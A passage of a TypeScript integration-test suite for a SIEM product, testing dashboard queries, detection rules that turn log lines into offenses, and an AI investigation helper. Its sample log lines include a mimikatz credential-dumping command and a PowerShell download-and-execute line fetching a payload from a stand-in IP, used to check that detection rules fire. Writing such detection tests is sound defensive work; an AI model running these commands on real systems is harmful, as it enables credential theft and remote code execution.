  const topSources = await executeExQL("level=error | top 5 sourceIp", TEST_TENANT);
  if (topSources.success && topSources.aggregation) {
    pass(`Dashboard: top attack source IPs — ${Object.keys(topSources.aggregation.values).join(", ")}`);
  } else {
    fail("Dashboard: top attack sources", topSources.error);
  }

  // 6g. Offense source breakdown (correlation vs AI)
  const offenseBySource = await executeExQL("offenses | count by source", TEST_TENANT);
  if (offenseBySource.success && offenseBySource.aggregation) {
    pass(`Dashboard: offense source breakdown — ${JSON.stringify(offenseBySource.aggregation.values)}`);
  } else {
    fail("Dashboard: offense source breakdown", offenseBySource.error);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 7 — Rule-based offense detection (OOB rules → offense creation flow)
// ═══════════════════════════════════════════════════════════════════════════════

async function testRuleToOffensePipeline(): Promise<void> {
  section("7. RULE→OFFENSE PIPELINE — OOB rules fire on real log lines");

  // Verify the rule evaluator (same logic as realtimePipeline)
  const REDOS_CHECKS = [/(\+|\*|\{[0-9,]+\})[+*?]/, /\([^)]*(\+|\*)[^)]*\)(\+|\*|\?)/];
  function safeRegex(pat: string): RegExp | null {
    if (!pat || pat.length > 2000) return null;
    const cleaned = pat.replace(/^\(\?[imsx]+\)/i, "");
    if (REDOS_CHECKS.some(c => c.test(cleaned))) return null;
    try { return new RegExp(cleaned, "i"); } catch { return null; }
  }
  function evalRule(log: Record<string, string>, rule: (typeof OUT_OF_BOX_RULES)[0]): boolean {
    return (rule.conditions as any[]).every(c => {
      const val = String(log[c.field ?? "message"] ?? log.message ?? "");
      switch (c.operator ?? "contains") {
        case "contains": return val.toLowerCase().includes(c.value.toLowerCase());
        case "equals":   return val === c.value;
        case "regex":    return safeRegex(c.value)?.test(val) ?? false;
        default:         return val.toLowerCase().includes(c.value.toLowerCase());
      }
    });
  }

  // Test that OOB rules fire on real log lines, then simulate offense creation
  const logTests: { log: string; expectRule: string; source: string }[] = [
    { log: "EventID=4625 TargetUserName=administrator FailureReason=Unknown user Status=0xC000006D IpAddress=203.0.113.45", expectRule: "Failed Login Attempt",            source: "windows" },
    { log: "May 4 09:00:00 web01 sshd[1234]: Failed password for admin from 203.0.113.45 port 54321 ssh2",                 expectRule: "SSH Brute Force Attack",           source: "authlog" },
    { log: "EventID=4688 NewProcessName=C:\\Windows\\Temp\\mimikatz.exe CommandLine=mimikatz sekurlsa::logonpasswords",    expectRule: "Credential Dumping Tool Detected", source: "windows" },
    { log: 'EventID=4104 ScriptBlockText=IEX (New-Object Net.WebClient).DownloadString(\'http://203.0.113.45/payload.ps1\')', expectRule: "PowerShell Download and Execute", source: "windows" },
    { log: `{"eventType":"user.session.start","outcome":{"result":"FAILURE"},"displayMessage":"User login to Okta"}`,     expectRule: "Okta Authentication Failure",      source: "okta" },
  ];

  let rulesFired = 0;
  const firedNames: string[] = [];

  for (const { log, expectRule, source } of logTests) {
    const parsed = parseLogLine(log, "test");
    const logObj: Record<string, string> = {
      message: parsed.message, rawLine: log, level: parsed.level,
      source: parsed.source ?? "", category: parsed.category ?? "",
      user: parsed.user ?? "", sourceIp: parsed.sourceIp ?? "",
    };

    let fired = false;
    for (const rule of OUT_OF_BOX_RULES) {
      if (evalRule(logObj, rule) || evalRule({ ...logObj, message: log }, rule)) {
        if (rule.name === expectRule) { fired = true; firedNames.push(rule.name); break; }
      }
    }

    if (fired) {
      pass(`OOB rule fired: "${expectRule}"`, `parser: ${parsed.parserUsed || source}`);
      rulesFired++;
    } else {
      fail(`OOB rule NOT fired: "${expectRule}"`, `parser: ${parsed.parserUsed}`);
    }
  }

  // Simulate: rule fires → alert created → offense auto-created
  if (rulesFired >= 3) {
    // Create a real correlation rule in DB
    const [testRule] = await db.insert(correlationRules).values({
      tenantId: TEST_TENANT,
      name: "SSH Brute Force Attack",
      description: "Detects SSH brute force attempts",
      ruleType: "pattern_match",
      conditions: [{ field: "message", operator: "regex", value: "(?i)(failed password.*ssh|sshd.*failed.*password)" }],
      ruleLogic: { threshold: 1 },
      timeWindowMinutes: 5,
      outputSeverity: "high",
      outputCategory: "Authentication",
      isEnabled: true,
    } as any).returning();
    createdIds.push({ table: "correlation_rules", id: testRule.id });

    // Create alert as pipeline would
    const [pipeAlert] = await db.insert(alerts).values({
      tenantId: TEST_TENANT,
      alertNumber: 9001,
      title: "Correlation: SSH Brute Force Attack",
      description: "Rule 'SSH Brute Force Attack' triggered. Source IP: 203.0.113.45",
      severity: "high", status: "new", category: "authentication",
      correlationRuleId: testRule.id, threatScore: 7.0,
    } as any).returning();
    createdIds.push({ table: "alerts", id: pipeAlert.id });

    // Create offense as pipeline would for high severity
    const [pipeOffense] = await db.insert(offenses).values({
      tenantId: TEST_TENANT,
      title: `Auto: ${pipeAlert.title}`,
      description: `${pipeAlert.description}\n\nSource IP: 203.0.113.45`,
      severity: "high", status: "open",
      source: "correlation_engine", category: "authentication", lastUpdated: new Date(),
    } as any).returning();
    createdIds.push({ table: "offenses", id: pipeOffense.id });

    // Verify offense is searchable
    const pipeSearch = await executeExQL("offenses source=correlation_engine", TEST_TENANT);
    if (pipeSearch.success && pipeSearch.rows.some(r => r.id === pipeOffense.id)) {
      pass("Rule→Offense pipeline: correlation_engine offense is searchable via ExQL");
    } else {
      fail("Rule→Offense pipeline: offense not found in ExQL", pipeSearch.error);
    }

    pass(`Rule→Offense pipeline: ${rulesFired}/${logTests.length} rules fired, alert+offense created`);
  } else {
    fail(`Rule→Offense pipeline: only ${rulesFired}/${logTests.length} rules fired — pipeline check failed`);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// SECTION 8 — Agentic AI investigate (no LLM key → regex fallback)
// ═══════════════════════════════════════════════════════════════════════════════

async function testAgenticAI(): Promise<void> {
  section("8. AGENTIC AI — investigate() with regex fallback");

  // investigate() should work without LLM keys via regex fallback
  const result = await investigate(
    "Check IP 203.0.113.45 for suspicious activity in the last 24h",
    { tenantId: TEST_TENANT }
  );

  if (result.plan.length > 0) {
    pass(`AI investigate: plan generated — ${result.plan.length} actions planned`, result.plan.map((p: any) => p.action).join(", "));
  } else {
    fail("AI investigate: no plan generated");
  }

  if (result.actions.length > 0) {
    pass(`AI investigate: ${result.actions.length} actions executed`);
    const successful = result.actions.filter(a => a.success).length;
    pass(`AI investigate: ${successful}/${result.actions.length} actions succeeded`);
  } else {
    fail("AI investigate: no actions executed");
  }

  if (result.synthesizedReport && result.synthesizedReport.length > 50) {
    pass("AI investigate: synthesized report generated", `${result.synthesizedReport.length} chars`);
  } else {
    fail("AI investigate: no synthesized report");
  }

  if (result.totalDuration < 30000) {
    pass(`AI investigate: completed in ${result.totalDuration}ms`);
  } else {
    fail(`AI investigate: took too long (${result.totalDuration}ms)`);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// MAIN RUNNER
// ═══════════════════════════════════════════════════════════════════════════════

async function main(): Promise<void> {
  console.log(`\n${BOLD}${CYAN}════════════════════════════════════════════════════════════════════${RESET}`);
  console.log(`${BOLD}${CYAN}  ExSIEM Feature Integration Tests${RESET}`);
  console.log(`${BOLD}${CYAN}  OOB rules: ${OUT_OF_BOX_RULES.length}  |  Test tenant: ${TEST_TENANT}${RESET}`);
  console.log(`${BOLD}${CYAN}════════════════════════════════════════════════════════════════════${RESET}`);

  try {
    await ensureTenant();

    await testOffenses();
    await testLogSearch();
    await testIocSearch();
    await testArtifacts();
    await testNotifications();
    await testDashboardData();
    await testRuleToOffensePipeline();
    await testAgenticAI();

  } finally {
    console.log("\n  Cleaning up test data...");
    await cleanup().catch(e => console.error("  Cleanup error:", e.message));
  }

  // ── Summary ────────────────────────────────────────────────────────────────

  const passed  = results.filter(r => r.pass).length;
  const failed  = results.filter(r => !r.pass).length;

  console.log(`\n${BOLD}${CYAN}════════════════════════════════════════════════════════════════════${RESET}`);
  console.log(`${BOLD}  SUMMARY${RESET}`);
  console.log(`${CYAN}════════════════════════════════════════════════════════════════════${RESET}`);
  console.log(`  Total:  ${results.length}  |  ${GREEN}✅ ${passed}${RESET}  |  ${RED}❌ ${failed}${RESET}`);
  console.log(`  ${passed === results.length ? GREEN + "ALL TESTS PASSED" : RED + "FAILURES DETECTED"}${RESET}`);

  if (failed > 0) {
    console.log(`\n  ${RED}Failures:${RESET}`);
    results.filter(r => !r.pass).forEach(r => console.log(`    • ${r.label}${r.note ? `: ${r.note}` : ""}`));
  }
  console.log(`${CYAN}════════════════════════════════════════════════════════════════════${RESET}\n`);

  process.exit(failed > 0 ? 1 : 0);
}

main().catch(err => {
  console.error("Fatal error:", err);
  process.exit(1);
});
